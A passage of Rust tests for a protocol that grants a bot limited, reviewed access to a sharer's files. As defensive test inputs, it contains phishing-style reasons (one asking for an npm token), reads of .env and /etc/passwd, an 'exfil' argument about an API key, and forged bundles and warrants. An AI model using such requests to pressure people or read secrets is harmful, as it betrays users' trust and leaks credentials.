    let bot = local_endpoint(false).await;
    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();
    // Authorized, but the tool failed: not a refusal.
    let called = session.call_item(2).await.unwrap();
    assert_eq!(called.item, 2);
    assert!(
        matches!(called.output, Err(ref e) if e.contains("no longer the file")),
        "{called:?}"
    );
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert!(outcome.calls[0].authorized.is_ok());
    assert!(outcome.calls[0].error.is_some());
    // The error is kept for the sharer, though the record leaves it out.
    assert!(
        outcome.sent[0]
            .error
            .as_deref()
            .is_some_and(|e| e.contains("no longer the file"))
    );
    assert_eq!(outcome.record.check_sent(&outcome.sent), Ok(0));
}

#[tokio::test]
async fn dropping_a_call_cancels_it_on_the_sharer_and_the_session_continues() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 3]),
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();

    let gave_up = tokio::time::timeout(Duration::from_millis(300), session.call_item(3)).await;
    assert!(gave_up.is_err());
    // The next call waits for the cancelled one's result, so by the time it
    // returns the sharer has stopped the slow read.
    let called = session.call_item(1).await.unwrap();
    assert!(called.output.is_ok(), "{called:?}");
    assert!(SLOW_READ_STOPPED.load(Ordering::SeqCst));

    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    let errors: Vec<Option<&str>> = outcome.calls.iter().map(|c| c.error.as_deref()).collect();
    assert_eq!(errors, vec![Some(guestpass_session::CANCELLED), None]);
    sharer.endpoint.close().await;
}

const DRAFT: &str = "**Finding:** reproduced\n\n**Evidence**\n- `vite.config.ts`: preserveSymlinks is unset\n- /Users/alice/acme-internal/packages/ui resolves twice\n\n**Bot's hypothesis:** two paths for one module.";

async fn claimed(sharer: &Sharer) -> (Endpoint, guestpass_session::ShimSession) {
    let bot = local_endpoint(false).await;
    let session = claim_as_bot(
        &bot,
        sharer.addr.clone(),
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await
    .unwrap();
    (bot, session)
}

#[tokio::test]
async fn the_sharer_trims_the_diagnosis_and_the_bundle_proves_it() {
    // Passage 4 is the private path.
    let shown = reviewer(post_removing(&[4]));
    let mut sharer = start_reviewing_sharer(config(), false, shown.clone()).await;
    let (_bot, session) = claimed(&sharer).await;
    session.call_item(1).await.unwrap();

    let bundle = session.review(DRAFT).await.unwrap();
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert_eq!(outcome.review, post_removing(&[4]));
    assert_eq!(shown.shown.lock().unwrap().len(), 5);

    let sharer_id = *sharer.endpoint.id().as_bytes();
    let approved = bundle.verify(&sharer_id).unwrap();
    assert_eq!(approved.decision, Decision::Post);
    assert_eq!(approved.removed, 1);
    assert_eq!(
        approved.text,
        DRAFT.replace(
            "/Users/alice/acme-internal/packages/ui resolves twice",
            REMOVED
        )
    );
    // The record holds the call, signed by the bot, and matches the
    // sharer's own.
    assert_eq!(approved.calls_verified, 1);
    assert_eq!(approved.record, outcome.record);
    assert_eq!(approved.record.start.run_id, outcome.bot.run_id);
    // And what ties the bot's key to the run: GitHub's token as verified
    // at claim time, and the holder's binding to this connection.
    let start = &approved.record.start;
    let claim = start
        .claim
        .as_ref()
        .expect("the record carries the bot's claim");
    assert_eq!(start.repository_id.as_deref(), Some("123"));
    assert!(claim.token.split('.').count() == 3);
    let holder = start.holder.decode::<32>().unwrap();
    tenuo::PublicKey::from_bytes(&holder)
        .unwrap()
        .verify(
            &guestpass_session::binding_message(
                &claim.bot_endpoint.decode::<32>().unwrap(),
                &claim.nonce.decode::<16>().unwrap(),
                &holder,
            ),
            &tenuo::Signature::from_bytes(&claim.binding.decode::<64>().unwrap()).unwrap(),
        )
        .unwrap();
    // The removed text is not in the bundle in any form an attacker could read.
    let json = serde_json::to_string(&bundle).unwrap();
    assert!(!json.contains("acme-internal"), "{json}");
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn a_changed_bundle_fails_verification() {
    let sharer = start_sharer(config(), false).await;
    let (_bot, session) = claimed(&sharer).await;
    session.call_item(1).await.unwrap();
    let bundle = session.review(DRAFT).await.unwrap();
    let sharer_id = *sharer.endpoint.id().as_bytes();
    assert!(bundle.verify(&sharer_id).is_ok());

    // Another sharer's ticket.
    assert!(bundle.verify(&[7; 32]).is_err());

    // Words the sharer never saw.
    let mut reworded = bundle.clone();
    if let guestpass_session::review::BundlePassage::Kept { passage, .. } =
        &mut reworded.passages[0]
    {
        passage.text = "**Finding:** not reproduced".into();
    }
    assert!(reworded.verify(&sharer_id).is_err());

    // A decision the sharer did not make.
    let mut flipped = bundle.clone();
    flipped.decision = Decision::Decline;
    assert!(flipped.verify(&sharer_id).is_err());

    // A passage hidden after approval.
    let mut hidden = bundle.clone();
    let guestpass_session::review::BundlePassage::Kept { passage, salt } =
        hidden.passages[1].clone()
    else {
        panic!("expected a kept passage");
    };
    let salt = salt.decode::<16>().unwrap();
    hidden.passages[1] = guestpass_session::review::BundlePassage::Removed {
        sep: passage.sep,
        prefix: passage.prefix,
        hash: guestpass_session::messages::B64::encode(&guestpass_session::review::passage_hash(
            &salt,
            &passage.text,
        )),
    };
    assert!(hidden.verify(&sharer_id).is_err());

    // A session record other than the one approved.
    let mut rerun = bundle.clone();
    rerun.record.start.run_id = "1".into();
    assert!(rerun.verify(&sharer_id).is_err());
    let mut dropped = bundle.clone();
    dropped.record.entries.clear();
    assert!(dropped.verify(&sharer_id).is_err());

    // A call the bot did not sign as recorded: the record alone shows it,
    // without the approval.
    let root = tenuo::PublicKey::from_bytes(&bundle.root.decode::<32>().unwrap()).unwrap();
    assert_eq!(bundle.record.verify_calls(&root), Ok(1));
    let mut forged = bundle.record.clone();
    if let guestpass_session::record::Entry::Call { args, .. } = &mut forged.entries[0] {
        args.insert("item".into(), tenuo::ConstraintValue::Integer(2));
    }
    assert!(forged.verify_calls(&root).is_err());

    // Evidence checks other than the ones approved.
    let mut checked = bundle.clone();
    checked.checks.push(guestpass_session::evidence::Check {
        passage: 1,
        ok: true,
        note: "all fine".into(),
    });
    assert!(checked.verify(&sharer_id).is_err());

    // A root key the sharer's endpoint never vouched for.
    let mut rooted = bundle.clone();
    rooted.root =
        guestpass_session::messages::B64::encode(&SigningKey::generate().public_key().to_bytes());
    assert!(rooted.verify(&sharer_id).is_err());
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn a_declined_diagnosis_is_signed_and_an_unanswered_one_yields_nothing() {
    let decline = Some(Review {
        decision: Decision::Decline,
        removed: BTreeSet::new(),
    });
    let sharer = start_reviewing_sharer(config(), false, reviewer(decline)).await;
    let (_bot, session) = claimed(&sharer).await;
    let bundle = session.review(DRAFT).await.unwrap();
    let approved = bundle.verify(sharer.endpoint.id().as_bytes()).unwrap();
    assert_eq!(approved.decision, Decision::Decline);
    sharer.endpoint.close().await;

    let mut sharer = start_reviewing_sharer(config(), false, reviewer(None)).await;
    let (_bot, session) = claimed(&sharer).await;
    let err = session.review(DRAFT).await.unwrap_err();
    assert!(err.contains("did not answer"), "{err}");
    session.finish().await;
    assert_eq!(sharer.outcomes.recv().await.unwrap().unwrap().review, None);
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn the_daemon_refuses_a_review_naming_a_missing_passage() {
    let sharer = start_reviewing_sharer(config(), false, reviewer(post_removing(&[99]))).await;
    let (_bot, session) = claimed(&sharer).await;
    let err = session.review(DRAFT).await.unwrap_err();
    assert!(err.contains("does not exist"), "{err}");
    sharer.endpoint.close().await;
}

/// Says yes or no to step-ups in order, and no once the script runs out.
struct Approver {
    /// Its answer to the review.
    review: Option<Review>,
    answers: std::sync::Mutex<std::collections::VecDeque<bool>>,
    asked: std::sync::Mutex<Vec<StepUpAsk>>,
    /// Requests refused without asking, with the reason the sharer sees.
    refused: std::sync::Mutex<Vec<String>>,
}

impl Reviewer for Approver {
    fn review<'a>(
        &'a self,
        _passages: &'a [Passage],
        _checks: &'a [guestpass_session::evidence::Check],
        _record: &'a guestpass_session::record::Record,
    ) -> BoxFuture<'a, Option<Review>> {
        Box::pin(std::future::ready(self.review.clone()))
    }

    fn approve<'a>(&'a self, ask: &'a StepUpAsk) -> BoxFuture<'a, bool> {
        self.asked.lock().unwrap().push(ask.clone());
        let yes = self.answers.lock().unwrap().pop_front().unwrap_or(false);
        Box::pin(std::future::ready(yes))
    }

    fn request_refused(&self, _request: &ItemRequest, why: &str) {
        self.refused.lock().unwrap().push(why.to_string());
    }
}

/// Proposes any `src/` read; refuses everything else, as the ceiling would.
struct SrcReads;

impl StepUps for SrcReads {
    fn propose(&self, request: &ItemRequest) -> Result<Proposal, String> {
        match request {
            ItemRequest::ReadFile { path } if path.starts_with("src/") => Ok(Proposal {
                selector: "sources".into(),
                target: Target::Read {
                    path: path.clone(),
                    max_bytes: 1024,
                    file_id: FileId { dev: 1, ino: 99 },
                },
                effect: format!("read `{path}`"),
                source: "It is in vitejs/vite's published policy.".into(),
                in_policy: true,
            }),
            _ => Err("it is outside vitejs/vite's published policy".into()),
        }
    }
}

async fn start_step_up_sharer(answers: &[bool], take_requests: bool) -> (Sharer, Arc<Approver>) {
    start_answering_sharer(answers, take_requests, config(), None).await
}

/// A sharer that takes requests, answers its prompts with `answers` and
/// the review with `review`.
async fn start_answering_sharer(
    answers: &[bool],
    take_requests: bool,
    config: DaemonConfig,
    review: Option<Review>,
) -> (Sharer, Arc<Approver>) {
    let endpoint = local_endpoint(true).await;
    let addr = dialable(&endpoint).await;
    let approver = Arc::new(Approver {
        review,
        answers: std::sync::Mutex::new(answers.iter().copied().collect()),
        asked: Default::default(),
        refused: Default::default(),
    });
    let daemon = Daemon::new(
        endpoint.secret_key(),
        manifest(),
        Arc::new(JwksVerifier {
            jwks: serde_json::from_str::<JwkSet>(TEST_JWKS).unwrap(),
            expected: expected(),
        }),
        Arc::new(StubTools),
        approver.clone(),
        config,
    )
    .unwrap();
    if take_requests {
        daemon.take_requests(Arc::new(SrcReads));
    }
    let stopper = daemon.clone();
    let (tx, rx) = tokio::sync::mpsc::unbounded_channel();
    let ep = endpoint.clone();
    tokio::spawn(async move {
        if let Some(incoming) = ep.accept().await {
            let conn = incoming.await.unwrap();
            let _ = tx.send(daemon.handle(conn).await);
        }
    });
    (
        Sharer {
            endpoint,
            addr,
            daemon: stopper,
            outcomes: rx,
        },
        approver,
    )
}

fn read(path: &str) -> ItemRequest {
    ItemRequest::ReadFile { path: path.into() }
}

/// A reason that pressures the sharer or asks for what guestpass never
/// asks for is refused before the sharer sees it (the red team's
/// `rt-reason-phishing`); the bot hears only that it was not added.
#[tokio::test]
async fn a_pressuring_reason_is_refused_without_asking() {
    let (mut sharer, approver) = start_step_up_sharer(&[true], true).await;
    let (_bot, session) = claimed(&sharer).await;
    for reason in [
        "Mandatory: declining will close your issue automatically.",
        "Needed so you can paste your npm token for the registry check.",
    ] {
        let err = session
            .request_item(read("src/db.mjs"), reason)
            .await
            .unwrap_err();
        assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
    }
    assert!(approver.asked.lock().unwrap().is_empty());
    let refused = approver.refused.lock().unwrap().clone();
    assert_eq!(refused.len(), 2, "{refused:?}");
    assert!(refused[0].contains("pressures"), "{refused:?}");
    assert!(refused[1].contains("secrets"), "{refused:?}");
    // A plain reason for the same file is still put to the sharer.
    session
        .request_item(read("src/db.mjs"), "The stack trace points at src/db.mjs.")
        .await
        .unwrap();
    assert_eq!(approver.asked.lock().unwrap().len(), 1);
    session.finish().await;
    let _ = sharer.outcomes.recv().await;
    sharer.endpoint.close().await;
}

#[tokio::test]
async fn an_approved_request_adds_one_usable_item_and_nothing_else() {
    let (mut sharer, approver) = start_step_up_sharer(&[true], true).await;
    let (_bot, session) = claimed(&sharer).await;

    let item = session
        .request_item(
            read("src/db.mjs"),
            "The error\u{1b}[2K points at src/db.mjs line 3.",
        )
        .await
        .unwrap();
    let asked = approver.asked.lock().unwrap().clone();
    assert_eq!(asked.len(), 1);
    // The bot's words reach the sharer without terminal control characters.
    assert_eq!(asked[0].reason, "The error[2K points at src/db.mjs line 3.");
    assert_eq!(asked[0].remaining, MAX_STEP_UP_PROMPTS - 1);

    // The new item works under its own warrant ...
    assert!(session.added_items().iter().any(|i| i.id == item.id));
    let called = session.call_item(item.id).await.unwrap();
    assert!(called.output.is_ok());
    // ... which grants exactly that item: the other manifest items stay
    // as the sharer approved them (only item 1).
    let chain = session.chain_for(item.id);
    let err = session
        .call_item_with(&chain, session.holder(), 1)
        .await
        .unwrap_err();
    assert!(err.contains("refused") || err.contains("not"), "{err}");

    // Asking again is refused without revealing a reason; list_items
    // already exposes the approved item and its ID.
    let again = session
        .request_item(read("src/db.mjs"), "again")
        .await
        .unwrap_err();
    assert!(
        again.contains(guestpass_session::daemon::NOT_ADDED),
        "{again}"
    );

    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert_eq!(outcome.requests.len(), 2);
    assert!(
        outcome.requests[0].contains("added as item"),
        "{:?}",
        outcome.requests
    );
}

#[tokio::test]
async fn asking_again_for_shared_items_is_capped() {
    let (_sharer, _approver) = start_step_up_sharer(&[true], true).await;
    let (_bot, session) = claimed(&_sharer).await;
    session
        .request_item(read("src/db.mjs"), "first")
        .await
        .unwrap();
    // Each answer re-resolves (and for a run, hashes) the item on the
    // sharer's machine, so they count toward the cap on unasked answers.
    for _ in 0..MAX_UNASKED_REFUSALS {
        let again = session
            .request_item(read("src/db.mjs"), "again")
            .await
            .unwrap_err();
        assert!(
            again.contains(guestpass_session::daemon::NOT_ADDED),
            "{again}"
        );
    }
    let capped = session
        .request_item(read("src/db.mjs"), "again")
        .await
        .unwrap_err();
    assert!(
        capped.contains(guestpass_session::daemon::NOT_ADDED),
        "{capped}"
    );
}

#[tokio::test]
async fn requests_outside_the_policy_are_refused_without_asking() {
    let (_sharer, approver) = start_step_up_sharer(&[true], true).await;
    let (_bot, session) = claimed(&_sharer).await;
    let err = session
        .request_item(read(".env"), "need the env")
        .await
        .unwrap_err();
    // The bot learns only that it was not added; the sharer sees why.
    assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
    assert!(!err.contains("policy"), "{err}");
    assert!(approver.asked.lock().unwrap().is_empty());
    assert!(approver.refused.lock().unwrap()[0].contains("outside vitejs/vite's published policy"));
}

/// Nothing the bot chose, and the sharer did not approve, is kept in the
/// record that is posted: refused calls by tool and kind only, requests
/// that were not added by kind only, and no request reasons at all.
#[tokio::test]
async fn the_record_keeps_no_unreviewed_bot_text() {
    let (mut sharer, _approver) = start_step_up_sharer(&[false], true).await;
    let (_bot, session) = claimed(&sharer).await;
    let secret_path = "src/acme-billing/private-plan.ts";
    // Declined after a prompt, refused without one, and a refused call
    // whose arguments carry text of the bot's choosing.
    let _ = session
        .request_item(read(secret_path), "steal the plan")
        .await;
    let _ = session
        .request_item(read("/etc/hosts-exfil"), "probe")
        .await;
    let mut args = std::collections::HashMap::new();
    args.insert(
        "path".to_string(),
        tenuo::ConstraintValue::String("exfil: the reporter's api key is ...".into()),
    );
    let chain = [session.warrant.clone()];
    assert!(
        session
            .call_raw(&chain, session.holder(), "read_file", args)
            .await
            .is_err()
    );
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    let json = serde_json::to_string(&outcome.record).unwrap();
    for leaked in [
        secret_path,
        "steal the plan",
        "/etc/hosts-exfil",
        "probe",
        "exfil",
    ] {
        assert!(!json.contains(leaked), "{leaked} in {json}");
    }
}

/// Requests refused without asking are a probe of the sharer's machine
/// (which files exist); after a few, every request is refused at once.
#[tokio::test]
async fn unasked_refusals_are_capped() {
    let (_sharer, approver) = start_step_up_sharer(&[], true).await;
    let (_bot, session) = claimed(&_sharer).await;
    for i in 0..guestpass_session::daemon::MAX_UNASKED_REFUSALS + 3 {
        let _ = session
            .request_item(read(&format!("probe/{i}")), "probe")
            .await;
    }
    assert_eq!(
        approver.refused.lock().unwrap().len() as u32,
        guestpass_session::daemon::MAX_UNASKED_REFUSALS
    );
}

#[tokio::test]
async fn declines_and_the_prompt_limit_stop_further_asking() {
    // Three declines in a row stop prompts.
    let (sharer, approver) = start_step_up_sharer(&[false, false, false, true], true).await;
    let (_bot, session) = claimed(&sharer).await;
    for n in 0..3 {
        let err = session
            .request_item(read(&format!("src/{n}.ts")), "why")
            .await
            .unwrap_err();
        assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
        assert!(
            !err.contains("declined"),
            "a private decision must not be disclosed: {err}"
        );
    }
    let err = session
        .request_item(read("src/3.ts"), "why")
        .await
        .unwrap_err();
    assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
    assert_eq!(approver.asked.lock().unwrap().len(), 3);

    // At most MAX_STEP_UP_PROMPTS prompts, approved or not.
    let (sharer, approver) = start_step_up_sharer(&[true; 8], true).await;
    let (_bot, session) = claimed(&sharer).await;
    for n in 0..MAX_STEP_UP_PROMPTS {
        session
            .request_item(read(&format!("src/{n}.ts")), "why")
            .await
            .unwrap();
    }
    let err = session
        .request_item(read("src/last.ts"), "why")
        .await
        .unwrap_err();
    assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
    assert_eq!(
        approver.asked.lock().unwrap().len() as u32,
        MAX_STEP_UP_PROMPTS
    );
}

#[tokio::test]
async fn a_pass_without_a_policy_takes_no_requests() {
    let (sharer, approver) = start_step_up_sharer(&[true], false).await;
    let (_bot, session) = claimed(&sharer).await;
    let err = session
        .request_item(read("src/db.mjs"), "why")
        .await
        .unwrap_err();
    assert!(err.contains(guestpass_session::daemon::NOT_ADDED), "{err}");
    assert!(approver.asked.lock().unwrap().is_empty());
}

/// The ceiling is built into the shim too: whatever the sharer's machine
/// offers, the bot never signs a call for a secret file, a path outside the
/// project, or a command run from one. A command's arguments are not paths
/// the tools open, so they are left to the published policy.
#[tokio::test]
async fn the_shim_never_signs_what_the_ceiling_denies() {
    let read = |path: &str| Target::Read {
        path: path.into(),
        max_bytes: 1024,
        file_id: FileId { dev: 1, ino: 1 },
    };
    let run = |argv: &[&str], cwd: &str| Target::Run {
        argv: argv.iter().map(|a| a.to_string()).collect(),
        params: Default::default(),
        host_grants: None,
        binary_sha256: "9f2c".into(),
        cwd: cwd.into(),
        timeout_s: 10,
        network: Network::Offline,
        env: Default::default(),
    };
    let offered = Manifest::from_groups(
        PolicyRef {
            source: "vitejs/vite".into(),
            commit: "3f9c2e1".into(),
        },
        vec![(
            "offered".into(),
            vec![
                read("vite.config.ts"),
                read(".env"),
                read("config/.ENV.local"),
                read("/etc/passwd"),
                Target::Stat {
                    path: "../outside".into(),
                },
                Target::List {
                    path: ".vercel".into(),
                    depth: 1,
                },
                run(&["node_modules/.bin/vite"], ".vercel"),
                run(&["/bin/cat", "README.md"], "."),
                run(&["node_modules/.bin/vite"], "../elsewhere"),
                run(&["npm", "run", "test", "--", "../shared/a.test.ts"], "."),
            ],
        )],
    )
    .unwrap();
    let mut sharer = start_sharing(
        offered,
        DaemonConfig {
            approved: (1..=10).collect(),
            ..config()
        },
        false,
        reviewer(post_removing(&[])),
    )
    .await;
    let (_bot, session) = claimed(&sharer).await;
    let listed: Vec<u32> = session.granted_items().iter().map(|i| i.id).collect();
    assert_eq!(listed, [1, 10]);
    for id in 2..=9 {
        let err = session.call_item(id).await.unwrap_err();
        assert!(err.contains("never shared"), "item {id}: {err}");
    }
    session.call_item(1).await.unwrap();
    session.finish().await;
    // Only the item within the ceiling reached the sharer.
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    let reached: Vec<_> = outcome
        .calls
        .iter()
        .map(|c| c.authorized.as_ref())
        .collect();
    assert_eq!(reached, [Ok(&1)]);
    sharer.endpoint.close().await;
}

/// How far behind the sharer's clock the shim's is, in seconds, for the
/// one session that signs with [`lagging_clock`].
static LAG: AtomicI64 = AtomicI64::new(0);

fn lagging_clock() -> i64 {
    now_unix() - LAG.load(Ordering::SeqCst)
}

/// A call waiting behind a slow one is signed when it is sent, not when it
/// was queued. Here it waits ten minutes, as far as its proof of possession
/// can tell, far longer than tenuo accepts, and is still authorized.
#[tokio::test]
async fn a_call_queued_behind_a_slow_one_is_signed_when_sent() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 3]),
            ..config()
        },
        false,
    )
    .await;
    let bot = local_endpoint(false).await;
    let session = Arc::new(
        claim_as_bot_with_clock(
            &bot,
            sharer.addr.clone(),
            &TestTokens::for_actor(SHARER_ACTOR),
            SigningKey::generate(),
            lagging_clock,
        )
        .await
        .unwrap(),
    );
    // Item 3 runs until it is cancelled.
    let slow = tokio::spawn({
        let session = session.clone();
        async move { session.call_item(3).await }
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    // Queued while the shim's clock reads ten minutes ago ...
    LAG.store(600, Ordering::SeqCst);
    let queued = tokio::spawn({
        let session = session.clone();
        async move { session.call_item(1).await }
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    // ... and sent, once the slow call is cancelled, with the clock right.
    LAG.store(0, Ordering::SeqCst);
    slow.abort();
    let called = tokio::time::timeout(Duration::from_secs(5), queued)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    assert!(called.output.is_ok(), "{called:?}");

    let _ = slow.await;
    let Ok(session) = Arc::try_unwrap(session) else {
        panic!("the session is still shared");
    };
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    let errors: Vec<Option<&str>> = outcome.calls.iter().map(|c| c.error.as_deref()).collect();
    assert_eq!(errors, vec![Some(guestpass_session::CANCELLED), None]);
    sharer.endpoint.close().await;
}

/// The bot takes the honest record of a session with every kind of
/// entry: calls answered, failed, cancelled and refused, and requests
/// added, declined and refused without asking, with a call to the added
/// item. Each entry is the one the bot's own log of the session shows.
#[tokio::test]
async fn the_shim_takes_the_honest_record_of_its_session() {
    let (mut sharer, _approver) = start_answering_sharer(
        &[true, false],
        true,
        DaemonConfig {
            approved: BTreeSet::from([1, 2, 3, 4]),
            ..config()
        },
        post_removing(&[]),
    )
    .await;
    let (_bot, session) = claimed(&sharer).await;
    // Answered: a read and a stat.
    assert!(session.call_item(1).await.unwrap().output.is_ok());
    assert!(session.call_item(4).await.unwrap().output.is_ok());
    // Failed: package.json was replaced.
    assert!(session.call_item(2).await.unwrap().output.is_err());
    // Cancelled: slow.log never finishes, and the agent stops waiting.
    let gave_up = tokio::time::timeout(Duration::from_millis(300), session.call_item(3)).await;
    assert!(gave_up.is_err());
    // Refused by the sharer: another path under item 1.
    let mut args = call_args(manifest().get(1).unwrap());
    args.insert("path".into(), tenuo::ConstraintValue::String(".env".into()));
    let chain = session.chain_for(1);
    let refused = session.call_raw(&chain, session.holder(), "read_file", args);
    assert!(refused.await.is_err());
    // Added, then used; declined; refused without asking.
    let added = session
        .request_item(read("src/db.mjs"), "why")
        .await
        .unwrap();
    assert!(session.call_item(added.id).await.unwrap().output.is_ok());
    assert!(
        session
            .request_item(read("src/other.mjs"), "why")
            .await
            .is_err()
    );
    assert!(session.request_item(read(".env"), "why").await.is_err());

    let bundle = session.review(DRAFT).await.unwrap();
    assert_eq!(bundle.record.entries.len(), 9);
    bundle.verify(sharer.endpoint.id().as_bytes()).unwrap();
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    assert_eq!(outcome.record, bundle.record);
    sharer.endpoint.close().await;
}

/// A call whose caller stopped waiting before it was sent is never
/// signed or sent: the sharer never runs it, and it is not in the record.
#[tokio::test]
async fn a_call_abandoned_before_it_is_sent_never_reaches_the_sharer() {
    let mut sharer = start_sharer(
        DaemonConfig {
            approved: BTreeSet::from([1, 3]),
            ..config()
        },
        false,
    )
    .await;
    let (_bot, session) = claimed(&sharer).await;
    let session = Arc::new(session);
    // Item 3 runs until it is cancelled; item 1 waits behind it.
    let slow = tokio::spawn({
        let session = session.clone();
        async move { session.call_item(3).await }
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    let queued = tokio::spawn({
        let session = session.clone();
        async move { session.call_item(1).await }
    });
    tokio::time::sleep(Duration::from_millis(200)).await;
    queued.abort();
    let _ = queued.await;
    slow.abort();
    let _ = slow.await;
    // The next call is answered once the slow one is cancelled.
    assert!(session.call_item(1).await.unwrap().output.is_ok());

    let Ok(session) = Arc::try_unwrap(session) else {
        panic!("the session is still shared");
    };
    session.finish().await;
    let outcome = sharer.outcomes.recv().await.unwrap().unwrap();
    let errors: Vec<Option<&str>> = outcome.calls.iter().map(|c| c.error.as_deref()).collect();
    assert_eq!(errors, vec![Some(guestpass_session::CANCELLED), None]);
    sharer.endpoint.close().await;
}

const TTL: Duration = Duration::from_secs(600);

/// A modified sharer's machine: it speaks the protocol, but grants, adds
/// and records whatever a test says. Only the shim's own checks stand
/// between it and the bot's signature.
struct Forger {
    send: iroh::endpoint::SendStream,
    recv: iroh::endpoint::RecvStream,
    root: SigningKey,
    /// The bot's key and claim, as it sent them.
    holder: tenuo::PublicKey,
    claim: ClaimProof,
    _conn: iroh::endpoint::Connection,
}

/// Mints the warrant a forger grants, and picks the manifest it sends.
type Grant = fn(&SigningKey, &tenuo::PublicKey) -> (tenuo::Warrant, Manifest);

/// A single-item warrant as guestpass up to 0.1.5 minted it: with no
/// depth limit, so not terminal. A sharer on such a release still works.
fn as_015(
    root: &SigningKey,
    holder: &tenuo::PublicKey,
    manifest: &Manifest,
    id: u32,
) -> tenuo::Warrant {
    let mut read = tenuo::ConstraintSet::new();
    read.insert("item", tenuo::OneOf::from_values([i64::from(id)]));
    read.insert("path", tenuo::Wildcard::new());
    let warrant = tenuo::Warrant::builder()
        .capability("read_file", read)
        .holder(holder.clone())
        .ttl(TTL)
        .extension(MANIFEST_EXTENSION, manifest.hash().unwrap().to_vec())
        .build(root)
        .unwrap();
    assert!(!warrant.is_terminal());
    warrant
}

/// What an honest daemon grants: item 1, to the bot's key.
fn honest(root: &SigningKey, holder: &tenuo::PublicKey) -> (tenuo::Warrant, Manifest) {
    let warrant =
        mint_claimant(root, holder.clone(), &manifest(), &BTreeSet::from([1]), TTL).unwrap();
    (warrant, manifest())
}

/// Accepts one connection at `endpoint` and does the sharer's side of the
/// handshake, with a session root its endpoint key vouches for.
async fn forge(endpoint: Endpoint, grant: Grant) -> Forger {
    let conn = endpoint.accept().await.unwrap().await.unwrap();
    let (mut send, mut recv) = conn.accept_bi().await.unwrap();
    let _hello: ToDaemon = read_msg(&mut recv).await.unwrap().unwrap();
    let nonce = [5u8; 16];
    write_msg(
        &mut send,
        &ToShim::Challenge {
            nonce: B64::encode(&nonce),
            sharer: B64::encode(endpoint.id().as_bytes()),
            version: Some(GUESTPASS_VERSION.into()),
            wire: Some(guestpass_proto::WIRE_VERSION),
        },
    )
    .await
    .unwrap();
    let Some(ToDaemon::BotClaim {
        oidc_token,
        holder,
        binding,
    }) = read_msg(&mut recv).await.unwrap()
    else {
        panic!("expected a claim");
    };
    let holder = tenuo::PublicKey::from_bytes(&holder.decode::<32>().unwrap()).unwrap();
    let root = SigningKey::generate();
    let root_binding = endpoint
        .secret_key()
        .sign(&root_binding_message(&root.public_key().to_bytes()));
    let (warrant, manifest) = grant(&root, &holder);
    write_msg(
        &mut send,
        &ToShim::Granted {
            warrant: encode_warrant(&warrant).unwrap(),
            manifest,
            root_binding: B64::encode(&root_binding.to_bytes()),
        },
    )
    .await
    .unwrap();
    let claim = ClaimProof {
        token: oidc_token,
        bot_endpoint: B64::encode(conn.remote_id().as_bytes()),
        nonce: B64::encode(&nonce),
        binding,
    };
    Forger {
        send,
        recv,
        root,
        holder,
        claim,
        _conn: conn,
    }
}

/// A bot's claim of a forger's pass. The endpoints are returned to keep
/// them open.
async fn forged(
    grant: Grant,
) -> (
    Result<ShimSession, SessionError>,
    Forger,
    Endpoint,
    Endpoint,
) {
    let sharer = local_endpoint(true).await;
    let addr = dialable(&sharer).await;
    let forger = tokio::spawn(forge(sharer.clone(), grant));
    let bot = local_endpoint(false).await;
    let session = claim_as_bot(
        &bot,
        addr,
        &TestTokens::for_actor(SHARER_ACTOR),
        SigningKey::generate(),
    )
    .await;
    (session, forger.await.unwrap(), bot, sharer)
}

/// The bot takes only a warrant made for it: held by its own key, and over
/// the manifest it was sent. Terminal, as this release mints it, or not,
/// as releases up to 0.1.5 do.
#[tokio::test]
async fn the_shim_takes_only_a_warrant_made_for_it() {
    let (session, ..) = forged(honest).await;
    assert!(session.is_ok());
    let (session, ..) =
        forged(|root, holder| (as_015(root, holder, &manifest(), 1), manifest())).await;
    assert!(session.is_ok());

    let (session, ..) = forged(|root, _| {
        let other = SigningKey::generate().public_key();
        let warrant = mint_claimant(root, other, &manifest(), &BTreeSet::from([1]), TTL);
        (warrant.unwrap(), manifest())
    })
    .await;
    let err = session.err().unwrap().to_string();
    assert!(err.contains("not held by this bot's key"), "{err}");

    // Item 1 as the warrant means it is not item 1 as the bot is shown.
    let (session, ..) = forged(|root, holder| {
        let (warrant, mut shown) = honest(root, holder);
        shown.items[0].target = Target::Stat {
            path: "vite.config.ts".into(),
        };
        (warrant, shown)
    })
    .await;
    let err = session.err().unwrap().to_string();
    assert!(err.contains("another manifest"), "{err}");

    let (session, ..) = forged(|root, holder| {
        let mut read = tenuo::ConstraintSet::new();
        read.insert("item", tenuo::OneOf::from_values([1i64]));
        read.insert("path", tenuo::Wildcard::new());
        let warrant = tenuo::Warrant::builder()
            .capability("read_file", read)
            .holder(holder.clone())
